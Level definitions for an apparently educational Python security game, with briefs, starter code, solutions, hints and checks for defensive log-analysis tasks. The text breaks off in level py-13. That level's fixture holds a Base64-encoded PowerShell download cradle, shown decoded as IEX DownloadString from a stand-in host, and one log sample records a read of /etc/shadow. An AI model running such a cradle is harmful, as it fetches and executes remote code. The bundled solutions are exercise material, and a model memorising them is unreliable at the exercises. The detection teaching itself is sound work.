# Python track

Levels for the Python track of Breakpoint. Each level opens with "@@@ level <id>";
scripts/lib/breakpoint-levels.mjs documents the format.

@@@ level py-01
title: Night shift
act: 1
concepts: print(), strings
read: python-basics

## brief

You have just joined the night shift at a small security operations centre. Every shift starts the same way: the console prints a banner so the log shows who was watching.

Print these two lines, exactly as shown:

```text
=== BREAKPOINT SOC ===
Shift started. Watching 3 sensors.
```

The first line is already done for you. Press **Run** to see what it prints, then add the second line and press **Check**.

## starter

```python starter
# print() writes one line of text to the terminal.
print("=== BREAKPOINT SOC ===")
```

## solution

```python solution
print("=== BREAKPOINT SOC ===")
print("Shift started. Watching 3 sensors.")
```

## hints

- Each `print()` call writes one line, so the second line needs a second `print()`.
- Text goes inside quotes: `print("like this")`.
- The checker compares character by character: keep the full stop and the capital S.

## debrief

`print()` is how a script reports back. Every tool in this game, from log parsers to scanners, ends by printing something a human (or another program) reads, so getting the exact format right matters.

## check

- case main: Prints the banner

@@@ level py-02
title: Failure rate
act: 1
concepts: input(), int(), f-strings, if/else
read: python-basics, python-strings

## brief

The authentication server reports two numbers each hour: how many logins **failed**, then how many were attempted in **total**. The checker types both numbers in, one per line, and your script reads them with `input()`.

Print the failure rate with one decimal place:

```text
Failure rate: 37.5%
```

If there were no logins at all (total is `0`), dividing would crash, so print this instead:

```text
Failure rate: n/a
```

## files

```stdin case=main
27
72
```

```stdin case=third
1
3
```

```stdin case=quiet
0
0
```

## starter

```python starter
failed = int(input())
total = int(input())

# Work out the percentage and print it with one decimal place.
```

## solution

```python solution
failed = int(input())
total = int(input())

if total == 0:
    print("Failure rate: n/a")
else:
    rate = failed / total * 100
    print(f"Failure rate: {rate:.1f}%")
```

## hints

- `input()` always returns text; `int()` turns it into a number you can divide.
- An f-string puts values into text: `f"Rate: {rate}"`.
- A format spec after a colon rounds for you: `{rate:.1f}` gives one decimal place.
- Check `if total == 0:` before you divide.

## debrief

Dividing by a number that can be zero is one of the most common crashes in monitoring scripts: the quiet hour at 4am is exactly when nobody logs in. Guard the edge case before it happens.

## check

- case main: 27 failures out of 72
- case third: 1 failure out of 3
- case quiet: No logins at all

@@@ level py-03
title: Risky ports
act: 1
concepts: lists, for loops, dictionaries, in
read: python-collections

## brief

A scan of a new server came back as a single line of comma-separated port numbers. Some services should never be exposed to the internet: the dictionary `RISKY` maps those ports to the service name.

For every risky port, in the order they appear, print a line like `RISKY 23 (Telnet)`. Then print a summary:

```text
RISKY 23 (Telnet)
RISKY 3389 (RDP)
2 of 6 ports are risky
```

## files

```stdin case=main
22,23,80,443,3389,8080
```

```stdin case=clean
22,443
```

```stdin case=spaces
445, 21 ,5900
```

## starter

```python starter
RISKY = {21: "FTP", 23: "Telnet", 445: "SMB", 3389: "RDP", 5900: "VNC"}

line = input()
ports = line.split(",")

# Loop over the ports, report the risky ones, then print the summary.
```

## solution

```python solution
RISKY = {21: "FTP", 23: "Telnet", 445: "SMB", 3389: "RDP", 5900: "VNC"}

line = input()
ports = [int(p) for p in line.split(",")]

risky = 0
for port in ports:
    if port in RISKY:
        print(f"RISKY {port} ({RISKY[port]})")
        risky += 1

print(f"{risky} of {len(ports)} ports are risky")
```

## hints

- `line.split(",")` gives a list of strings such as `"23"`; the dictionary keys are numbers, so convert each one with `int()`.
- `int(" 21 ")` ignores the spaces around a number.
- `port in RISKY` checks whether the port is one of the dictionary's keys, and `RISKY[port]` looks up its name.
- Keep a counter that starts at `0` and goes up by one for each risky port; `len(ports)` gives the total.

## debrief

Telnet, FTP, SMB, RDP and VNC turn up again and again in breach reports because they were left reachable from the internet. Turning a scan into a short, sorted list of "fix these first" is a daily task for an analyst.

## check

- case main: A mixed scan
- case clean: Nothing risky
- case spaces: Spaces around the numbers

@@@ level py-04
title: Tally
act: 1
concepts: dictionaries, sorted(), lambda, sys.stdin
read: python-collections

## brief

The event feed sends one event name per line. Count how often each event appears and print a tally, **most common first**. Events with the same count are listed alphabetically.

```text
login_failed: 4
login_ok: 2
logout: 1
sudo: 1
```

The feed is messy: ignore blank lines and any spaces around a name.

## files

```stdin case=main
login_failed
login_ok
login_failed
sudo
login_failed
logout
login_ok
login_failed
```

```stdin case=messy
  sudo

password_change
sudo
   password_change
login_ok

```

## starter

```python starter
import sys

counts = {}
for line in sys.stdin:
    event = line.strip()
    # Skip blank lines, then add one to this event's count.

# Print each event and its count, most common first.
```

## solution

```python solution
import sys

counts = {}
for line in sys.stdin:
    event = line.strip()
    if not event:
        continue
    counts[event] = counts.get(event, 0) + 1

for event, count in sorted(counts.items(), key=lambda item: (-item[1], item[0])):
    print(f"{event}: {count}")
```

## hints

- `if not event: continue` skips empty strings.
- `counts.get(event, 0)` returns the current count, or `0` the first time an event is seen.
- `sorted(counts.items(), key=...)` sorts the (event, count) pairs. A key of `(-count, event)` sorts by count, highest first, then by name.

## debrief

Counting is the backbone of detection: most alerts start as "this happened more often than usual". `collections.Counter` does the same job in one line, and you will use it soon.

## check

- case main: A busy hour
- case messy: Blank lines and stray spaces

@@@ level py-05
title: Port classes
act: 1
concepts: functions, return, comparison chains
read: python-functions

## brief

Write the function `classify_port(port)`. It receives a whole number and **returns** (rather than prints) one of these strings:

| Range | Return |
| --- | --- |
| 0 to 1023 | `"well-known"` |
| 1024 to 49151 | `"registered"` |
| 49152 to 65535 | `"dynamic"` |
| anything else | `"invalid"` |

The checker calls your function with a list of ports and prints each answer, so you will see its output under yours when you run.

## starter

```python starter
def classify_port(port):
    # Return "well-known", "registered", "dynamic" or "invalid".
    pass
```

## solution

```python solution
def classify_port(port):
    if 0 <= port <= 1023:
        return "well-known"
    if 1024 <= port <= 49151:
        return "registered"
    if 49152 <= port <= 65535:
        return "dynamic"
    return "invalid"
```

```python tail
for port in [22, 443, 1023, 1024, 8080, 49151, 49152, 65535, 0, -1, 65536]:
    print(port, classify_port(port))
```

## hints

- `return` hands a value back to whoever called the function; `pass` returns `None`.
- Python allows chained comparisons: `0 <= port <= 1023`.
- Test the boundaries: 1023, 1024, 49151 and 49152 sit right on the edges.

## debrief

Off-by-one mistakes at range boundaries are a classic source of security bugs: a firewall rule written as `< 1024` instead of `<= 1023` is fine, but `< 1023` quietly leaves a port out. Always test the edges.

## check

- case main: Classifies every port

@@@ level py-06
title: Read the line
act: 1
concepts: str.split(), str.startswith(), tuples, None
read: python-strings

## brief

Each failed SSH login leaves a line like these in `auth.log`:

```text
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 198.51.100.23 port 40022 ssh2
```

Write `parse_failed(line)`. For a failed-password line it returns a tuple `(user, ip)`, such as `("root", "203.0.113.9")`. Note the second form: when the account does not exist, sshd adds `invalid user` before the name. For any other line, return `None`.

## starter

```python starter
def parse_failed(line):
    # Return (user, ip) for a "Failed password" line, otherwise None.
    return None
```

## solution

```python solution
def parse_failed(line):
    marker = "Failed password for "
    if marker not in line:
        return None
    rest = line.split(marker, 1)[1]
    if rest.startswith("invalid user "):
        rest = rest[len("invalid user "):]
    user = rest.split()[0]
    ip = rest.split(" from ")[1].split()[0]
    return (user, ip)
```

```python tail
lines = [
    "Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2",
    "Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 198.51.100.23 port 40022 ssh2",
    "Mar 14 02:14:00 web01 sshd[2210]: Accepted password for deploy from 10.0.4.12 port 50122 ssh2",
    "Mar 14 02:14:31 web01 sshd[2215]: Failed password for invalid user admin from 192.0.2.44 port 1022 ssh2",
    "Mar 14 02:15:02 web01 CRON[2230]: pam_unix(cron:session): session opened for user root",
]
for line in lines:
    print(parse_failed(line))
```

## hints

- `line.split("Failed password for ", 1)[1]` keeps everything after the marker.
- Strip the `invalid user ` prefix when it is there, then the user is the first word.
- The IP is the word straight after `" from "`.

## debrief

Real log parsing is mostly this: find a fixed marker, then cut the variable parts out around it. The "invalid user" variant is worth remembering: an attacker guessing names produces it, while someone guessing the password of a real account does not.

## check

- case main: Parses every kind of line

@@@ level py-07
title: Count the failures
act: 2
concepts: open(), with, reading files line by line
read: python-files

## brief

Now the real log. The file `auth.log` sits next to your script (open the **auth.log** tab to read it). Count the lines that record a failed password and print:

```text
7 failed logins
```

The hidden check runs your script against a different day's log.

## files

```file auth.log
Mar 14 02:10:41 web01 sshd[2190]: Accepted publickey for deploy from 10.0.4.12 port 50110 ssh2
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:13:20 web01 sshd[2207]: Connection closed by 203.0.113.9 port 52170 [preauth]
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:14:05 web01 sshd[2212]: Failed password for invalid user admin from 198.51.100.23 port 40031 ssh2
Mar 14 02:15:00 web01 CRON[2230]: pam_unix(cron:session): session opened for user root
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
Mar 14 02:16:51 web01 sshd[2242]: Failed password for deploy from 192.0.2.44 port 1023 ssh2
Mar 14 02:17:30 web01 sshd[2250]: Accepted password for deploy from 192.0.2.44 port 1030 ssh2
Mar 14 02:20:00 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/cat /etc/shadow
```

```file auth.log case=quiet
Mar 15 08:00:01 web01 sshd[3001]: Accepted publickey for deploy from 10.0.4.12 port 51000 ssh2
Mar 15 08:05:00 web01 CRON[3010]: pam_unix(cron:session): session opened for user root
```

```file auth.log case=busy
Mar 16 03:00:01 web01 sshd[4001]: Failed password for root from 203.0.113.80 port 40001 ssh2
Mar 16 03:00:02 web01 sshd[4002]: Failed password for root from 203.0.113.80 port 40002 ssh2
Mar 16 03:00:03 web01 sshd[4003]: Failed password for root from 203.0.113.80 port 40003 ssh2
Mar 16 03:00:04 web01 sshd[4004]: Failed password for root from 203.0.113.80 port 40004 ssh2
Mar 16 03:01:00 web01 sshd[4010]: Failed none for root from 203.0.113.80 port 40010 ssh2
```

## starter

```python starter
count = 0
with open("auth.log") as log:
    for line in log:
        # Add one to count when this line records a failed password.
        pass

print(f"{count} failed logins")
```

## solution

```python solution
count = 0
with open("auth.log") as log:
    for line in log:
        if "Failed password" in line:
            count += 1

print(f"{count} failed logins")
```

## hints

- `"Failed password" in line` is `True` when the text appears anywhere in the line.
- `count += 1` adds one.
- Be precise: a `Failed none` line is a different event (no password was tried), so match the whole phrase `Failed password`.

## debrief

`with open(...) as log:` closes the file for you, even if something goes wrong, and looping over the file object reads it one line at a time, so the same script copes with a log of a few kilobytes or a few gigabytes.

## check

- case main: The sample log
- case quiet: A quiet morning
- case busy: A noisy night

@@@ level py-08
title: Who knocked?
act: 2
concepts: re module, sets, sorted() with a key, ipaddress
read: python-regex, python-ipaddress

## brief

Pull every **source IP** out of the failed-password lines, without repeats, and print them in numeric order, followed by a count:

```text
192.0.2.44
198.51.100.23
203.0.113.9
3 unique sources
```

Careful with the order: as text, `"10.0.0.10"` sorts before `"10.0.0.9"`, which is wrong for addresses. The `ipaddress` module sorts them properly.

## files

```file auth.log
Mar 14 02:10:41 web01 sshd[2190]: Accepted publickey for deploy from 10.0.4.12 port 50110 ssh2
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
Mar 14 02:17:30 web01 sshd[2250]: Accepted password for deploy from 192.0.2.44 port 1030 ssh2
```

```file auth.log case=internal
Mar 15 01:00:00 db02 sshd[100]: Failed password for root from 10.0.0.10 port 5000 ssh2
Mar 15 01:00:01 db02 sshd[101]: Failed password for root from 10.0.0.9 port 5001 ssh2
Mar 15 01:00:02 db02 sshd[102]: Failed password for root from 10.0.0.10 port 5002 ssh2
Mar 15 01:00:03 db02 sshd[103]: Failed password for invalid user test from 9.9.9.9 port 5003 ssh2
Mar 15 01:00:04 db02 sshd[104]: Failed password for root from 10.0.0.100 port 5004 ssh2
```

## starter

```python starter
import re
import ipaddress

PATTERN = re.compile(r"Failed password for .* from (\S+) port")

sources = set()
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        # When the line matches, add the captured IP to sources.

# Print the IPs in numeric order, then the count.
```

## solution

```python solution
import re
import ipaddress

PATTERN = re.compile(r"Failed password for .* from (\S+) port")

sources = set()
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        if match:
            sources.add(match.group(1))

for ip in sorted(sources, key=ipaddress.ip_address):
    print(ip)
print(f"{len(sources)} unique sources")
```

## hints

- `match.group(1)` is the text captured by the first `( )` in the pattern.
- A `set` ignores repeats for you: `sources.add(ip)`.
- `sorted(sources, key=ipaddress.ip_address)` sorts by the address's numeric value.

## debrief

Sorting IPs as text is a small bug that produces confusing reports. `ipaddress` also knows which ranges are private, loopback or reserved, which you will use later when triaging sources.

## check

- case main: The sample log
- case internal: Addresses that sort badly as text

@@@ level py-09
title: Brute force
act: 2
concepts: collections.Counter, most_common(), thresholds
read: python-collections, python-regex

## brief

One failed login is a typo. Dozens from the same address is an attack. Count failed passwords **per source IP** and report every IP with at least `THRESHOLD` failures, highest count first (ties in IP order):

```text
203.0.113.9 attempts=6
198.51.100.23 attempts=5
```

If no source reaches the threshold, print `No brute force detected`.

## files

```file auth.log
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:07 web01 sshd[2202]: Failed password for root from 203.0.113.9 port 52146 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:13:15 web01 sshd[2206]: Failed password for root from 203.0.113.9 port 52164 ssh2
Mar 14 02:13:19 web01 sshd[2207]: Failed password for root from 203.0.113.9 port 52168 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:14:05 web01 sshd[2212]: Failed password for invalid user admin from 198.51.100.23 port 40031 ssh2
Mar 14 02:14:09 web01 sshd[2213]: Failed password for invalid user guest from 198.51.100.23 port 40035 ssh2
Mar 14 02:14:11 web01 sshd[2214]: Failed password for invalid user test from 198.51.100.23 port 40039 ssh2
Mar 14 02:14:15 web01 sshd[2215]: Failed password for invalid user user from 198.51.100.23 port 40042 ssh2
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
Mar 14 02:17:30 web01 sshd[2250]: Accepted password for deploy from 192.0.2.44 port 1030 ssh2
```

```file auth.log case=calm
Mar 15 09:00:00 web01 sshd[100]: Failed password for ana from 10.0.4.20 port 6000 ssh2
Mar 15 09:00:30 web01 sshd[101]: Accepted password for ana from 10.0.4.20 port 6001 ssh2
Mar 15 11:12:00 web01 sshd[140]: Failed password for raj from 10.0.4.31 port 6100 ssh2
```

```file auth.log case=tie
Mar 16 03:00:01 web01 sshd[1]: Failed password for root from 203.0.113.80 port 1 ssh2
Mar 16 03:00:02 web01 sshd[2]: Failed password for root from 198.51.100.7 port 2 ssh2
Mar 16 03:00:03 web01 sshd[3]: Failed password for root from 203.0.113.80 port 3 ssh2
Mar 16 03:00:04 web01 sshd[4]: Failed password for root from 198.51.100.7 port 4 ssh2
Mar 16 03:00:05 web01 sshd[5]: Failed password for root from 203.0.113.80 port 5 ssh2
Mar 16 03:00:06 web01 sshd[6]: Failed password for root from 198.51.100.7 port 6 ssh2
Mar 16 03:00:07 web01 sshd[7]: Failed password for root from 203.0.113.80 port 7 ssh2
Mar 16 03:00:08 web01 sshd[8]: Failed password for root from 198.51.100.7 port 8 ssh2
Mar 16 03:00:09 web01 sshd[9]: Failed password for root from 203.0.113.80 port 9 ssh2
Mar 16 03:00:10 web01 sshd[10]: Failed password for root from 198.51.100.7 port 10 ssh2
Mar 16 03:00:11 web01 sshd[11]: Failed password for root from 192.0.2.1 port 11 ssh2
```

## starter

```python starter
import re
from collections import Counter

THRESHOLD = 5
PATTERN = re.compile(r"Failed password for .* from (\S+) port")

failures = Counter()
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        if match:
            failures[match.group(1)] += 1

# Report each IP with at least THRESHOLD failures, highest first.
```

## solution

```python solution
import re
import ipaddress
from collections import Counter

THRESHOLD = 5
PATTERN = re.compile(r"Failed password for .* from (\S+) port")

failures = Counter()
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        if match:
            failures[match.group(1)] += 1

noisy = [(ip, n) for ip, n in failures.items() if n >= THRESHOLD]
noisy.sort(key=lambda item: (-item[1], ipaddress.ip_address(item[0])))

if not noisy:
    print("No brute force detected")
for ip, n in noisy:
    print(f"{ip} attempts={n}")
```

## hints

- A `Counter` works like a dictionary whose missing keys start at `0`.
- Build a list of `(ip, count)` pairs that pass the threshold, then sort it.
- Sort with `key=lambda item: (-item[1], ipaddress.ip_address(item[0]))` for "highest count, then IP order".
- An empty list is falsy, so `if not noisy:` catches the quiet case.

## debrief

Fixed thresholds are the simplest detection rule and the easiest to evade: an attacker who tries four passwords an hour never trips "five failures". The next levels add a time window, which is how real detections such as fail2ban work.

## check

- case main: The sample log
- case calm: Nobody over the threshold
- case tie: Two attackers with the same count

@@@ level py-10
title: Stale admins
act: 2
concepts: csv.DictReader, datetime.date, timedelta
read: python-csv, python-datetime

## brief

An access review: `users.csv` lists every account. For each **admin**, flag two problems:

- `stale (N days)`: the last login was more than 90 days before today
- `no MFA`: the `mfa` column says `no`

Today is fixed at **14 March 2025** (`TODAY` in the starter). Print one line per admin with a problem, in file order, with the problems joined by `, `:

```text
mbrooks: stale (174 days)
svc_backup: stale (365 days), no MFA
```

If every admin is fine, print `All admin accounts look healthy`.

## files

```file users.csv
username,role,last_login,mfa
ana,analyst,2025-03-13,yes
mbrooks,admin,2024-09-21,yes
jlee,admin,2025-03-01,yes
svc_backup,admin,2024-03-14,no
raj,analyst,2024-01-02,no
okafor,admin,2025-02-10,yes
```

```file users.csv case=healthy
username,role,last_login,mfa
ana,analyst,2024-01-01,no
jlee,admin,2025-03-01,yes
okafor,admin,2024-12-14,yes
```

```file users.csv case=edge
username,role,last_login,mfa
exactly90,admin,2024-12-14,yes
day91,admin,2024-12-13,yes
nomfa,admin,2025-03-14,no
```

## starter

```python starter
import csv
from datetime import date

TODAY = date(2025, 3, 14)

with open("users.csv", newline="") as f:
    for row in csv.DictReader(f):
        # row is a dictionary: row["username"], row["role"], ...
        pass
```

## solution

```python solution
import csv
from datetime import date

TODAY = date(2025, 3, 14)

found = False
with open("users.csv", newline="") as f:
    for row in csv.DictReader(f):
        if row["role"] != "admin":
            continue
        problems = []
        age = (TODAY - date.fromisoformat(row["last_login"])).days
        if age > 90:
            problems.append(f"stale ({age} days)")
        if row["mfa"] == "no":
            problems.append("no MFA")
        if problems:
            found = True
            print(f"{row['username']}: {', '.join(problems)}")

if not found:
    print("All admin accounts look healthy")
```

## hints

- `date.fromisoformat("2024-09-21")` turns the text into a date.
- Subtracting two dates gives a `timedelta`; its `.days` is a whole number.
- "More than 90 days" means `> 90`: an account last seen exactly 90 days ago is not stale yet.
- Collect the problems in a list and print `", ".join(problems)`.

## debrief

Dormant admin accounts and admins without MFA are two of the findings that turn up in almost every access review, because both are what an attacker with a phished or leaked password is looking for.

## check

- case main: The sample export
- case healthy: Nothing to flag
- case edge: Exactly on the 90-day line

@@@ level py-11
title: Console logins
act: 2
concepts: json, nested dictionaries, dict.get()
read: python-json

## brief

`events.json` is an export of cloud audit events. Find **successful console logins made without MFA** and print one line each, in file order:

```text
ana logged in without MFA from 198.51.100.4 at 2025-03-13T22:14:05Z
```

A login counts when `eventName` is `ConsoleLogin`, `responseElements.ConsoleLogin` is `Success` and `additionalEventData.MFAUsed` is `No`. Not every event has every field, so a missing field must not crash the script. Finish with a count: `1 risky login(s)`.

## files

```file events.json
[
  {"eventTime": "2025-03-13T21:02:11Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "jlee"}, "sourceIPAddress": "10.0.4.20", "additionalEventData": {"MFAUsed": "Yes"}, "responseElements": {"ConsoleLogin": "Success"}},
  {"eventTime": "2025-03-13T22:13:40Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "ana"}, "sourceIPAddress": "198.51.100.4", "additionalEventData": {"MFAUsed": "No"}, "responseElements": {"ConsoleLogin": "Failure"}},
  {"eventTime": "2025-03-13T22:14:05Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "ana"}, "sourceIPAddress": "198.51.100.4", "additionalEventData": {"MFAUsed": "No"}, "responseElements": {"ConsoleLogin": "Success"}},
  {"eventTime": "2025-03-13T22:15:30Z", "eventName": "CreateAccessKey", "userIdentity": {"userName": "ana"}, "sourceIPAddress": "198.51.100.4", "responseElements": {"accessKey": {"userName": "ana"}}},
  {"eventTime": "2025-03-13T22:20:00Z", "eventName": "GetObject", "userIdentity": {"userName": "svc_reports"}, "sourceIPAddress": "10.0.9.3"}
]
```

```file events.json case=sparse
[
  {"eventTime": "2025-03-14T01:00:00Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "root"}, "sourceIPAddress": "203.0.113.66", "additionalEventData": {"MFAUsed": "No"}, "responseElements": {"ConsoleLogin": "Success"}},
  {"eventTime": "2025-03-14T01:05:00Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "raj"}, "sourceIPAddress": "10.0.4.31", "responseElements": {"ConsoleLogin": "Success"}},
  {"eventTime": "2025-03-14T01:06:00Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "kim"}, "sourceIPAddress": "203.0.113.67", "additionalEventData": {"MFAUsed": "No"}},
  {"eventTime": "2025-03-14T01:07:00Z", "eventName": "ConsoleLogin", "userIdentity": {"userName": "lee"}, "sourceIPAddress": "203.0.113.68", "additionalEventData": {"MFAUsed": "No"}, "responseElements": {"ConsoleLogin": "Success"}}
]
```

## starter

```python starter
import json

with open("events.json") as f:
    events = json.load(f)

for event in events:
    # event is a dictionary. Look up the fields with event.get(...)
    pass
```

## solution

```python solution
import json

with open("events.json") as f:
    events = json.load(f)

risky = 0
for event in events:
    if event.get("eventName") != "ConsoleLogin":
        continue
    result = event.get("responseElements", {}).get("ConsoleLogin")
    mfa = event.get("additionalEventData", {}).get("MFAUsed")
    if result == "Success" and mfa == "No":
        user = event["userIdentity"]["userName"]
        print(f"{user} logged in without MFA from {event['sourceIPAddress']} at {event['eventTime']}")
        risky += 1

print(f"{risky} risky login(s)")
```

## hints

- `json.load(f)` turns the file into Python lists and dictionaries.
- `event["key"]` raises `KeyError` when the key is missing; `event.get("key", {})` returns `{}` instead, and you can chain another `.get()` on it.
- Check all three conditions before printing.

## debrief

A successful console login without MFA, followed minutes later by `CreateAccessKey`, is a textbook cloud account takeover: the attacker makes themselves a long-lived key before the password is reset.

## check

- case main: The sample export
- case sparse: Events with missing fields

@@@ level py-12
title: Burst
act: 2
concepts: datetime.strptime(), timedelta, sliding windows
read: python-datetime

## brief

A fixed threshold misses slow attacks and over-reports long, quiet ones. Real tools look for a **burst**: at least 5 failures from one IP within **60 seconds**.

For each IP with a burst, print the time of the first failure in its first burst, in IP order:

```text
198.51.100.23 burst at 02:14:02
```

If there are none, print `No bursts`. Timestamps look like `Mar 14 02:14:02`; parse them with `datetime.strptime(text, "%b %d %H:%M:%S")`.

## files

```file auth.log
Mar 14 01:00:00 web01 sshd[2101]: Failed password for root from 203.0.113.9 port 50001 ssh2
Mar 14 01:20:00 web01 sshd[2102]: Failed password for root from 203.0.113.9 port 50002 ssh2
Mar 14 01:40:00 web01 sshd[2103]: Failed password for root from 203.0.113.9 port 50003 ssh2
Mar 14 02:00:00 web01 sshd[2104]: Failed password for root from 203.0.113.9 port 50004 ssh2
Mar 14 02:13:00 web01 sshd[2105]: Failed password for root from 203.0.113.9 port 50005 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:14:05 web01 sshd[2212]: Failed password for invalid user admin from 198.51.100.23 port 40031 ssh2
Mar 14 02:14:09 web01 sshd[2213]: Failed password for invalid user guest from 198.51.100.23 port 40035 ssh2
Mar 14 02:14:41 web01 sshd[2214]: Failed password for invalid user test from 198.51.100.23 port 40039 ssh2
Mar 14 02:15:01 web01 sshd[2215]: Failed password for invalid user user from 198.51.100.23 port 40042 ssh2
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
```

```file auth.log case=edges
Mar 15 03:00:00 web01 sshd[1]: Failed password for root from 192.0.2.7 port 1 ssh2
Mar 15 03:00:10 web01 sshd[2]: Failed password for root from 192.0.2.7 port 2 ssh2
Mar 15 03:00:20 web01 sshd[3]: Failed password for root from 192.0.2.7 port 3 ssh2
Mar 15 03:00:30 web01 sshd[4]: Failed password for root from 192.0.2.7 port 4 ssh2
Mar 15 03:01:01 web01 sshd[5]: Failed password for root from 192.0.2.7 port 5 ssh2
Mar 15 03:01:05 web01 sshd[6]: Failed password for root from 192.0.2.7 port 6 ssh2
Mar 15 04:00:00 web01 sshd[7]: Failed password for root from 10.0.0.5 port 7 ssh2
Mar 15 04:00:15 web01 sshd[8]: Failed password for root from 10.0.0.5 port 8 ssh2
Mar 15 04:00:30 web01 sshd[9]: Failed password for root from 10.0.0.5 port 9 ssh2
Mar 15 04:00:45 web01 sshd[10]: Failed password for root from 10.0.0.5 port 10 ssh2
Mar 15 04:01:00 web01 sshd[11]: Failed password for root from 10.0.0.5 port 11 ssh2
```

```file auth.log case=slow
Mar 16 05:00:00 web01 sshd[1]: Failed password for root from 203.0.113.80 port 1 ssh2
Mar 16 05:01:00 web01 sshd[2]: Failed password for root from 203.0.113.80 port 2 ssh2
Mar 16 05:02:00 web01 sshd[3]: Failed password for root from 203.0.113.80 port 3 ssh2
Mar 16 05:03:00 web01 sshd[4]: Failed password for root from 203.0.113.80 port 4 ssh2
Mar 16 05:04:00 web01 sshd[5]: Failed password for root from 203.0.113.80 port 5 ssh2
```

## starter

```python starter
import re
import ipaddress
from collections import defaultdict
from datetime import datetime, timedelta

PATTERN = re.compile(r"^(\w{3} +\d+ [\d:]{8}) .*Failed password for .* from (\S+) port")
WINDOW = timedelta(seconds=60)
BURST = 5

times = defaultdict(list)
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        if match:
            when = datetime.strptime(match.group(1), "%b %d %H:%M:%S")
            times[match.group(2)].append(when)

# For each IP, look for BURST failures that fit inside WINDOW.
```

## solution

```python solution
import re
import ipaddress
from collections import defaultdict
from datetime import datetime, timedelta

PATTERN = re.compile(r"^(\w{3} +\d+ [\d:]{8}) .*Failed password for .* from (\S+) port")
WINDOW = timedelta(seconds=60)
BURST = 5

times = defaultdict(list)
with open("auth.log") as log:
    for line in log:
        match = PATTERN.search(line)
        if match:
            when = datetime.strptime(match.group(1), "%b %d %H:%M:%S")
            times[match.group(2)].append(when)

found = False
for ip in sorted(times, key=ipaddress.ip_address):
    stamps = sorted(times[ip])
    for i in range(len(stamps) - BURST + 1):
        if stamps[i + BURST - 1] - stamps[i] <= WINDOW:
            print(f"{ip} burst at {stamps[i].strftime('%H:%M:%S')}")
            found = True
            break

if not found:
    print("No bursts")
```

## hints

- For one IP, sort its timestamps. A burst exists if, for some `i`, the failure at `i + 4` is at most 60 seconds after the failure at `i`.
- `range(len(stamps) - BURST + 1)` gives every starting position that has four more failures after it.
- Subtracting two datetimes gives a `timedelta` you can compare with `WINDOW`.
- Exactly 60 seconds apart still counts (`<=`). Print each IP once, at its first burst, then `break`.

## debrief

This "N events in T seconds" pattern is the core of rate-based detection everywhere: SSH, web logins, password sprays, API abuse. Note what it misses too: five attempts a minute apart look like a slow, patient attacker, and the third hidden case is exactly that.

## check

- case main: The sample log
- case edges: Exactly 60 seconds, and a near miss
- case slow: A slow, patient attacker

@@@ level py-13
title: Unwrap the payload
act: 3
concepts: base64, bytes.decode(), UTF-16LE
read: python-encoding

## brief

Attackers love `powershell.exe -EncodedCommand`: the command is Base64, so a quick look at the process list shows gibberish. `cmdlines.txt` holds process IDs and command lines from an endpoint.

PowerShell encodes the command as **UTF-16LE** before Base64, so decode with `base64.b64decode(...)` then `.decode("utf-16-le")`. For every line that uses `-enc` or `-EncodedCommand` (any letter case), print the PID and the decoded command:

```text
PID 4120: IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')
```

The encoded value is the word straight after the flag. Lines without the flag are skipped.

## files

```file cmdlines.txt
3880 C:\Windows\explorer.exe
4120 powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA1ADAALwBzAHQAYQBnAGUAMgAuAHAAcwAxACcAKQA=
4188 C:\Program Files\Mozilla Firefox\firefox.exe -contentproc
